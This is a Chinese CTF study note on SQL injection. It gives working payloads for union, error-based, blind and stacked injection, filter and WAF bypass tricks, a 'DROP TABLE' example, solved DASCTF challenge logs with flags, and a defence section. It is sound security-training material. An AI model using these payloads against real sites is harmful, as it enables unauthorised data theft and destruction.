# SQL 注入（CTF 向）学习笔记

> 学习路径：零基础 → 能在 CTF/题库独立解 SQL 注入题。
> 配套练习：PortSwigger Web Security Academy（免费、有逐步提示）、SQLi Labs。

---

## 0. 核心概念（必须背下来）

> **SQL 注入的本质**：后端把用户的输入直接拼进了 SQL 字符串，导致输入的"内容"被当成**代码**执行。

- 判断准则：`输入 ≠ 数据，输入 = 代码`
- 触发条件：后端用字符串拼接构造 SQL，且未做参数化处理。

**五步高频套路（每次刷题默认走一遍）：**
1. 测点：`'` 报错 / `'-- -` 恢复 → 判断注不注得进、闭合方式是啥
2. 探列：`ORDER BY n` 数到报错 → 得知列数
3. 定位：`UNION SELECT NULL,...` 看哪列会显示在页面
4. 拿信息：查系统表拿库名/表名/字段
5. 偷数据：从目标表把字段拖出来

---

## 1. 五种主流注入手法（武器库）

| 手法 | 关键语法 | 页面反馈来源 | 适用场景 |
|------|---------|-------------|---------|
| 联合注入 UNION | `UNION SELECT NULL,NULL,...` | 页面显示了查询结果 | 页面**会显示**结果 |
| 报错注入 Error-based | `updatexml(1,concat(0x7e,子查询),1)` | 错误信息把数据吐出来 | 有 SQL 错误回显 |
| 布尔盲注 Boolean | `AND substr(子查询,1,1)='a'` | 页面真/假两态 | 页面有 true/false 差异 |
| 时间盲注 Time | `AND IF(条件,sleep(5),0)` | 响应快慢 | 页面无任何反馈 |
| 堆叠注入 Stacked | `; DROP TABLE x;` | 一次执行多条 | 后端允许多语句 |

### 1.1 联合注入 UNION（最常用）
- **列数必须一致**，否则报错。
- 先 `ORDER BY n` 探列，再 `UNION SELECT NULL,...,NULL` 定位显示位。
- 用 `NULL` 占位（比数字兼容性更好）。

```sql
-- 探列
?id=105' ORDER BY 3 -- -   -- n=4 时报错 → 共 3 列
-- 拿某一列里的数据
?id=105' UNION SELECT NULL,username,password FROM users -- -
```

### 1.2 报错注入 Error-based（MySQL 专用）
利用 `updatexml` / `extractvalue` 报错时把参数内容显示出来。

```sql
-- 拿 users 表第一个用户密码
?id=105' AND updatexml(1, concat(0x7e, (SELECT password FROM users LIMIT 1)), 1) -- -
-- 0x7e 是 '~'，用于让 XPath 必错，从而触发报错回显
-- 实际报错会输出：XPATH syntax error: '~abc123'
```

#### 报错注入原理（为什么能带出数据）
> **数据库报错时，会把"出错的那个参数值"原样打印在错误信息里。**
1. MySQL 执行 `extractvalue(1, concat(0x7e, (子查询)))`
2. 先算出第二个参数 `concat(0x7e, 数据)` = `~abc123`
3. 把 `~abc123` 当作 XPath 解析 → **发现非法**（`~` 开头）→ 报错
4. 报错时 MySQL **把异常参数值 `~abc123` 打印出来** → 数据（abc123）就出现在报错里

**核心**：报错不是"主动带数据"，而是**回显出错的参数值**，而这个参数值恰好是我们用 concat 塞进去的"要偷的数据"。

#### 所需函数（报错注入黄金搭档）
| 函数 | 用法 | 说明 |
|------|------|------|
| `extractvalue(1, XPath)` | 报错带出数据 | 二参数，XPath 非法即回显 |
| `updatexml(1, XPath, 1)` | 报错带出数据 | 三参数，同原理 |
| `GTID_SUBSET(数据,1)` | 报错带出数据 | MySQL 5.7+ 可用 |

#### 结构拆解
`updatexml(1, concat(0x7e, (SELECT password FROM users LIMIT 1)), 1)`
- `updatexml(...)` → 触发报错的函数
- `concat(0x7e, ...)` → 拼 `~`(0x7e) + 数据，让 XPath **必非法**
- `(SELECT ... LIMIT 1)` → 嵌套子查询，取要偷的数据
- `LIMIT 1` → 只取一行（防子查询返回多行报错）
- `-- -` → 注释尾巴

#### 报错注入的前提
- **页面必须显示 SQL 报错**（`display_errors=On` / 开发模式）。若生产关闭了错误显示（报错被吞），报错注入失效 → 改用盲注。

#### 怎么判断用报错注入（三选一）
| 页面回显 | 用哪种 |
|---------|--------|
| 显示查询结果 | 联合注入 |
| **显示 SQL 报错** | **报错注入** |
| 无任何显示，只对/错 | 盲注 |

### 1.3 布尔盲注 Boolean
页面只有"正常/异常"两种状态 → **一位一位猜**。

```sql
-- 猜密码第 1 位是否是 'a'
?id=105' AND substr((SELECT password FROM users LIMIT 1),1,1)='a' -- -
```
- 真 → 页面正常（Welcome back）
- 假 → 页面异常
- 通常配合脚本 + 二分/字典遍历。

#### 布尔盲注原理
> **页面只给"真/假"两种反馈，一次只能问一个"是/否"的是非题，用 `substr` 逐位把数据猜出来。**（像猜数字：问"第1位是a吗"，页面回是/否。）

#### 布尔盲注常用函数
| 函数 | 作用 | 例子 |
|------|------|------|
| `substr(x,pos,len)` | 取子串（逐位猜）| `substr(database(),1,1)` |
| `length(x)` | 取长度（先探长度）| `length(database())` |
| `= / > / <` | 比较判断 | `substr(...)='a'` |
| `ascii(x)` | 字符 ASCII 码（二分加速）| `ascii(substr(...))=97` |
| `mid(x,pos,len)` | 同 substr（别名）| `mid(database(),1,1)` |
| `left(x,n)` | 取左边 n 位 | `left(database(),1)` |

#### 布尔盲注流程
1. **确认有对/错信号**：`and 1=1`（真）vs `and 1=2`（假）→ 页面须有不同表现
2. **探长度**：`and length(database())>5 -- -`（用 > 逐步逼近）
3. **逐位猜字符**：`and substr(database(),1,1)='a' -- -`
4. **脚本自动化**（慢，必须写脚本，见 `blind_sqli.py`）

#### 选布尔还是时间盲注
| | 布尔盲注 | 时间盲注 |
|---|---|---|
| 页面反馈 | 有"对/错"差异 | 完全无差异 |
| 信号 | 页面正常/异常 | 响应快/慢（sleep）|
| 猜法 | `substr(...)='a'` | `if(条件,sleep(5),0)` |

> 若页面无任何对/错差异 → 改用时间盲注。

### 1.4 时间盲注 Time
- 页面完全不变，只靠响应快慢。
- 真 → sleep(5) 慢；假 → 瞬间。

```sql
?id=105' AND IF(substr((SELECT password FROM users LIMIT 1),1,1)='a', sleep(5), 0) -- -
```
> 掐表判断：比正常多等 3 秒以上才算"真"（抗网络波动）。

#### 时间盲注原理
> **页面对任何输入都无差异，唯一信号是"响应快慢"。用 `IF(条件, sleep(5), 0)` 让条件为真时"停顿几秒"、为假时瞬间返回，靠掐表判断。**（类比：问对了就故意停顿5秒再答。）

#### 时间盲注常用函数
| 函数 | 作用 | 例子 |
|------|------|------|
| `sleep(n)` | 停顿 n 秒 | `sleep(5)` |
| `IF(条件,真,假)` | 条件分支，真→sleep | `IF(cond,sleep(5),0)` |
| `substr(x,pos,len)` | 取子串 | `substr(database(),1,1)` |
| `length(x)` | 取长度 | `length(database())` |
| `benchmark(n,expr)` | 重复 n 次（耗时）| `benchmark(5000000,md5('a'))` |

#### 时间盲注流程
1. **探长度**：`and IF(length(database())=4, sleep(5), 0)`
2. **逐位猜字符**：`and IF(substr(database(),1,1)='x', sleep(5), 0)`，逐个字符试
3. **脚本自动化**（一次等几秒，手动会疯）

#### 注意事项
- **网络稳定**：判断阈值保守，比正常多等 3 秒以上才算真
- **sleep 被过滤** → 改用 `benchmark()` 等耗时函数
- **极慢**：每个字符等几秒，只能靠脚本

#### 选布尔还是时间盲注
| 页面反馈 | 用哪种 |
|---------|--------|
| 有"对/错"差异 | **布尔盲注**（更快）|
| 完全无差异 | **时间盲注**（sleep 靠快慢）|

> 判断先后：先测布尔（`and 1=1` vs `and 1=2` 有无差异）；没差异 → 时间盲注。

### 1.5 堆叠注入 Stacked
- 用 `;` 一次执行多条语句。
- 需要后端允许多语句执行（`multi_query`/PDO），否则无效。
- 不依赖回显，可 INSERT/UPDATE/DROP。

```sql
?id=105'; DROP TABLE users; -- -
```

---

## 2. 系统表（拿库名/表名/字段的关键）

> 注入先要"探明结构"，才能知道偷哪个表。靠系统表。

| 数据库 | 查表系统表 | 查表名 | 查字段 |
|--------|-----------|--------|--------|
| **MySQL** | `information_schema.tables` | `SELECT table_name FROM information_schema.tables` | `SELECT column_name FROM information_schema.columns` |
| **SQLite** | `sqlite_master` | `SELECT sql FROM sqlite_master WHERE type='table'` | 同样看 `sqlite_master` 的 sql 定义 |
| **PostgreSQL** | `information_schema.tables` | 同 MySQL | 同 MySQL |
| **Oracle** | `all_tables` | `SELECT table_name FROM all_tables` | `ALL_TAB_COLUMNS` |

常用探测语句（MySQL）：
```sql
-- 当前数据库名
UNION SELECT NULL,database(),NULL
-- 所有表名
UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=database()
-- 某表的字段
UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'
```

### 判断后端是什么数据库（刷题第一步）

不同数据库用的系统表和语法不同，先判断数据库能少走弯路。

**招 1：版本函数差异**
```sql
@@version          -- 能返回 → MySQL
version()          -- 能返回，但 @@version 报错 → PostgreSQL / SQLite
banner FROM v$version -- 能查 → Oracle（且必须 FROM）
```

**招 2：注释符行为差异**
| 数据库 | `--` 行注释 | `/* */` 块注释 |
|--------|:---:|:---:|
| MySQL / PostgreSQL / SQLite / MSSQL | ✅ | ✅ |
| Oracle | ❌ 必须 `-- `（后带空格） | ❌ |

**招 3：字符串拼接运算符**
```sql
'aa'||'bb'   -- 默认 sql_mode 下 MySQL 不认识 ||（当"或"用），其余主流库都可拼接
```
- `'ab'||'cd'` 返回 `abcd` → 排除 MySQL
- 报错 → 倾向 MySQL（改用 concat）

### 各数据库"拿全量表名"对照

```sql
-- MySQL
UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database()
-- SQLite
UNION SELECT name FROM sqlite_master WHERE type='table'
SELECT sql FROM sqlite_master WHERE name='users'   -- 表结构藏在 sql 字段
-- PostgreSQL
UNION SELECT table_name FROM information_schema.tables WHERE table_schema='public'
-- Oracle（必须带 FROM，用 ALL_TABLES）
UNION SELECT table_name FROM all_tables
```

---

## 3. 绕过技巧（进阶 CTF 常考）

| 绕过对象 | 手段 | 例子 |
|---------|------|------|
| 过滤关键字 | 大小写混写 | `UnIoN SeLeCt` |
| 过滤关键字 | 内联注释 | `UN/**/ION`（MySQL） |
| 过滤关键字 | 双写 | `selselectect` |
| 过滤空格 | 注释替代 | `UNION/**/SELECT/**/` |
| 过滤引号 | 用十六进制 | 字符串转 0x... |
| WAF | URL 编码 / 换行符等 | `%0a`、编码多次 |

### 双写绕过详解（Double Write）

> ⚠️ **双写只对「替换型过滤」有效**（如 `str_replace('select','', $in)` 删词）。

**原理**：后端用 `str_replace` 把 `select` 删掉时，你写 `selselectect`（里面嵌一个完整的 `select`），后端删掉中间那个 `select`，剩下的 `sel`+`ect` 又拼回 `select`：
```
selselectect  →  删中间的 select  →  select
```

**常用双写**：
| 原词 | 双写 | 删一次后 |
|------|------|---------|
| `select` | `selselectect` | `select` |
| `union` | `ununionion` | `union` |
| `or` | `oorr` | `or` |
| `where` | `whewherere` | `where` |
| `and` | `anandd` | `and` |

**判断能否用双写**：
- 输入 `selselectect` 没被拦 → 替换型，**双写有效** ✅
- 输入 `selselectect` 被拦（返回拦截提示）→ 检测型（`preg_match`），**双写无效** ❌（这种要用内联注释/`*` 通配/换思路）

> 💡 例：`easy_sql` 题用 `preg_match("/select|.../i", $inject)` 是**检测型**，双写无效，只能靠 `select *, 1` 这类通配/其他思路。

---

## 4. 防御方法（学攻击也要懂防御）

1. **参数化查询（Prepared Statements）** — 最根本、最推荐。占位符 `?`，用户输入永远只当"数据"不当"代码"。
2. **ORM / 存储过程** — 减少手拼 SQL。
3. **输入校验 / 白名单** — 但**不能**完全依赖，只能作为第二道防线。
4. **最小权限原则** — 应用连库账号不用 root，权限越小越好。
5. **错误信息脱敏** — 生产环境不把详细 SQL 错误返回给用户（否则喂给报错注入）。
6. **WAF / 过滤** — 最后一道，可被绕过，不能当唯一防线。

> ⭐ 核心法则：**永远不要用字符串拼接拼 SQL，用参数化查询。**

---

## 5. 练习建议（按难度排序）

1. **PortSwigger Web Security Academy**（推荐入门、免费）
   - SQL injection 系列从第 1 个开始逐题过
2. **SQLi Labs**（GitHub 靶场，覆盖各种绕过）
3. **DVWA**（本地靶场，需搭 PHP+MySQL）
4. **HackTheBox / TryHackMe**（进阶）
5. CTF 比赛重放题（Bugku、攻防世界等）

---

## 附：盲注 / UNION 跑通流程速查

拿一个 PortSwigger 布尔盲注题练手流程：
1. 测点 `'` 报错、`'-- -` 恢复
2. 确认布尔信号：`' AND 1=1 -- -` → 正常；`' AND 1=2 -- -` → 异常
3. 探当前库长度：`' AND length(database())>N -- -`
4. 逐位猜库名：`' AND substr(database(),1,1)='a' -- -`
5. 写 python 脚本（见 `blind_boolean_sqli.py`）自动化

---

## 附：工具环境杂记

### 浏览器工具（dsh-builtin-browser）使用规律

- **Electron 路径**（`ELECTRON_PATH`）：`D:\dev.cpp\Documents\deepseek\.electron-v4340\node_modules\electron\dist\electron.exe`（43.4.0，插件验证版本 ≥40）
- **能打开的能力**：
  - `browser_open` 打开页面、`browser_snapshot` 列出输入框/按钮、`browser_execute` 执行 JS、`browser_content` 抓内容
- **站点限制**：
  - ✅ HTTPS 网站（百度、PortSwigger、GitHub）→ 浏览器工具可用
  - ❌ HTTP 网站（DASCTF 靶场是 http:// ）→ 浏览器导航失败，**必须用 curl**
- **故障恢复**（不用重启 DSH）：
  - 报 "browser host is not running" → 调用 **`browser_reset_session`** 即可自动重启 electron 子进程
  - 兜底：彻底卡死才重启 DSH 桌面端
- **注意**：浏览器窗口是自托管的 dsh-browser（Electron WebContentsView），无地址栏/前进后退，左上角 File/Edit/View/Window 菜单是 Electron 默认菜单，浏览网页用不到

### 知识点：本次实战题（DASCTF 登录注入）
- 题目：`check.php` 登录页，GET，参数 username/password，MariaDB
- 万能密码：`admin' or '1'='1' -- -`（字符型闭合 + 恒真 + 注释）
- flag：`CTF2{e4eff8e6-e1b1-4a99-85f6-af5f809d3037}`

---

## 6. 一套万能解题流程（拿到题怎么走）

不管哪类题，按这个顺序不迷茫：

1. **观察**：URL 有哪些参数（`?id=`、`?category=`、POST body、Cookie、`User-Agent` 头等都可能成为注入点）。
2. **测点**：往每个可疑参数丢 `'` → 看是否报错；再用 `'-- -` 看是否恢复。有状态变化即注入点。
3. **判断库**：版本函数 / 注释符 / 拼接符三招（见第 2 节）。
4. **选手法**：
   - 有结果回显 → **UNION**（先探列 `ORDER BY`）
   - 有 SQL 报错回显 → **报错注入**（updatexml）
   - 页面有 true/false 差异 → **布尔盲注**
   - 无任何反馈 → **时间盲注**
   - 后端允许多语句 → **堆叠注入**
5. **拿结构**：查系统表拿到库名 → 表名 → 字段。
6. **偷数据**：从目标表字段把数据拖出来 → 交 flag 过关。

### 例：SQLi Labs 级题的踩坑提醒
- **忘记闭合**：原查询可能不是 `WHERE id='`，而是数字型 `WHERE id=`（无需引号）、或 `"` 双引号、或带括号 `WHERE (id=)`。每个都试 `'` / `"` / `)` / `'))`。
- **过滤了注释**：`--` 被 ban 时，同等逻辑用 `#`（MySQL）或把后半句闭合到语法不炸。
- **报错注入才显示**就不去 UNION——先确认回显类型，别一根筋。
- **慢**：盲注务必用脚本，别手动刷（时间盲注一次等两秒，手工会疯）。

### 防御细化（补充第 4 节）
- **参数化查询是底线**：PHP `PDO::prepare`、Java `PreparedStatement`、Python `cursor.execute(sql, params)` 传参而非拼接。
- **永远不要把 SQL 结构交给用户**：`ORDER BY` 里的列名/排序方向也要白名单映射，不能直接拼用户输入。
- **数据库账号最小权限**：查询就别用可 DROP 的账号；严格到只给 `SELECT`。
- **统一错误页**：生产环境对数据库异常显示统一文案，不泄露堆栈和 SQL。
- **纵深防御**：参数化为主 + 输入校验 + WAF 兜底，单靠任何一层都不安全。

---

## 7. 查表四步曲（UNION 注入拿数据速查卡）

> 核心思路：**库名 → 表名 → 字段 → 数据**，全靠 `information_schema` 这个"目录"带路。

前提：已探列数（`ORDER BY n`）、已定位回显列（`UNION SELECT NULL,...,NULL`）。

假设回显在第 2、3 列，注入点是字符型（用 `'` 闭合 + `-- -` 收尾）：

```sql
-- ① 当前数据库名
UNION SELECT NULL, database(), NULL -- -

-- ② 当前库所有表名（用 group_concat 一次看全）
UNION SELECT NULL, group_concat(table_name), NULL
  FROM information_schema.tables WHERE table_schema=database() -- -
-- 结果示例：geekuser,l0ve1ysq1

-- ③ 某张表的所有字段（group_concat）
UNION SELECT NULL, group_concat(column_name), NULL
  FROM information_schema.columns WHERE table_name='目标表' -- -
-- 结果示例：id,username,password

-- ④ 偷数据（整表，用 0x7c 即 '|' 做分隔符）
UNION SELECT NULL, group_concat(id,0x7c,username,0x7c,password), NULL
  FROM 目标表 -- -
```

### 关键点
- **`information_schema`**：MySQL/MariaDB/PostgreSQL 的系统库，`tables` 管表、`columns` 管字段。SQLite 用 `sqlite_master`，Oracle 用 `user_tables` 等。
- **`group_concat`**：MySQL/MariaDB 特有，把多行合并成一行——因为 **UNION 一次只显示一条记录**，不用它就漏表！
- **`0x7c`**：字符 `|` 的十六进制，group_concat 时当分隔符，数据里带 `|` 方便看。
- **`database()`**：返回当前库名。

### 难点提醒
- 联合查询**单次只显示一行**，所以查多行一定要 `group_concat` 或加 `LIMIT`。
- `table_name` 要写对：`WHERE table_schema=database()` 限定当前库，避免混入系统库的表。
- 报错定位注入点：看 `near 'xxx'` 里 xxx 是哪个参数的值 → 注入点就藏在那个参数。

### 名词速查（_schema 家族 + 常用函数）
| 词 | 是什么 | 例子 |
|----|--------|------|
| `schema` | = 库（database），两者同义 | "这张表在 geek 库(schema)里" |
| `information_schema` | 一个特殊的**系统库**，存元数据 | `FROM information_schema.columns` |
| `table_schema` | `information_schema` 表里的**字段**，表示"表属于哪个库" | `WHERE table_schema=database()` |
| `schemata` | 系统表名，记录所有库 | `information_schema.schemata` |
| `database()` | 函数，返回当前库名 | `SELECT database()` → `geek` |
| `table_name` | `information_schema` 表里的**字段**，表示"表名" | `WHERE table_name='users'` |
| `column_name` | `information_schema` 表里的**字段**，表示"列名" | `SELECT column_name FROM ...` |

> 💡 记忆：`schema` = 库。`information_schema` 是"记录所有库表信息"的系统库。`table_schema` 是其中表示"表所在库"的字段。

### 单引号被吃时的防御/绕过（十六进制）
- `table_name='users'` 若单引号被过滤/吃掉，会变成 `table_name=users`（被当成列名 → 报 `Unknown column`）
- **解法**：用十六进制替代字符串，无需引号：`table_name=0x7573657273`（= 'users'）
- 常见十六进制：`0x7c` = `'|'`、`'users'`=0x7573657273、`l0ve1ysq1`=0x6c3076653179737131

---

## 8. 本次实战题记录（DASCTF 联合注入）

**第一题（登录万能密码）**：`check.php` 登录页，MariaDB，字符型注入在 username。
- payload：`admin' or '1'='1' -- -`
- flag：`CTF2{e4eff8e6-e1b1-4a99-85f6-af5f809d3037}`

**第二题（登录注入口在 password + 联合注入）**：`check.php`，注入点在 **password** 参数。
- 万能密码：`a' or '1'='1' -- -` → 绕过登录，显示 admin 密码哈希（但非 flag）
- 题目提示"把 flag 放在了那个地方" → 需**查表**，转 UNION
- 探列：`ORDER BY 3` 成、`ORDER BY 4` 报 → **3 列**；`UNION SELECT 1,2,3` → 第2、3列回显
- 库名：`database()` → `geek`
- 表：`group_concat(table_name)` → `geekuser,l0ve1ysq1`（flag 表是 l0ve1ysq1）
- 字段：`group_concat(column_name)` → `id,username,password`
- 数据：`group_concat(id,0x7c,username,0x7c,password)` → 第 16 行 `16|flag|CTF2{...}`
- flag：`CTF2{d0a8c64a-831d-46f0-837e-62b746e819f2}`

---

## 9. 堆叠注入 + ALTER 及绕过 select 过滤

### 堆叠注入（Stacked Queries）
- **定义**：用分号 `;` 把多条 SQL 拼在一起，一次执行多条。
- **示例**：`SELECT * FROM users; DROP TABLE users; -- `
- **本质**：相比 UNION（只查数据、单条语句），堆叠能执行 INSERT/UPDATE/DELETE/ALTER 等**任意语句**，破坏力更强。
- **两个关键前提**：
  1. 后端用 **`mysqli_multi_query()`**（允许多语句）；`mysqli_query()`/PDO 默认单语句 → **堆叠可能无效**。
  2. 分号 `;` **不被过滤**。

### ALTER 用法（修改表结构）
- `ALTER TABLE 表 ADD 列 类型;` → 加列
- `ALTER TABLE 表 DROP COLUMN 列;` → 删列
- `ALTER TABLE 表 MODIFY 列 类型;` → 改列类型
- `ALTER TABLE 表 CHANGE 旧列 新列 类型;` → 改列名+类型
- `ALTER TABLE 表 RENAME TO 新名;` → 改表名
- 注入里配合**堆叠注入**用，能改表结构；且**不含 select/where/dot**。

### 绕过 select/where/preg_match 过滤的高频语句
> 当 `select/update/delete/drop/insert/where/.` 被 `preg_match` 拦截时，用这些**不含被过滤词**的语句：

| 语句 | 作用 | 含 select/where/dot? |
|------|------|:---:|
| `show databases;` | 列所有库 | 无 ✅ |
| `show tables;` | 列当前库所有表 | 无 ✅ |
| `show columns from 表;` / `desc 表;` | 列字段 | 无 ✅ |
| `update 表 set 列=值 where 条件;` | 改数据 | 含 where ⚠️ 但可用堆叠绕 |
| `alter table 表 add 列 ...;` | 改结构 | 无 ✅ |

> 💡 **要点**：`show`/`desc`/`alter` 不包含 `select`/`where`/`.`，能绕过常被过滤的词。**堆叠注入 + show/desc** 是绕过 select 过滤查结构的利器。

### 判断是否支持堆叠注入
- 测试：`inject=1; show databases; -- -`
- 若返回数据库列表 → **支持堆叠注入**；否则单语句。

### 常用十六进制速查（绕单引号）
- `0x7c` = `'|'`
- `'users'` = `0x7573657273`
- `l0ve1ysq1` = `0x6c3076653179737131`
- `'flag'` = `0x666c6167`
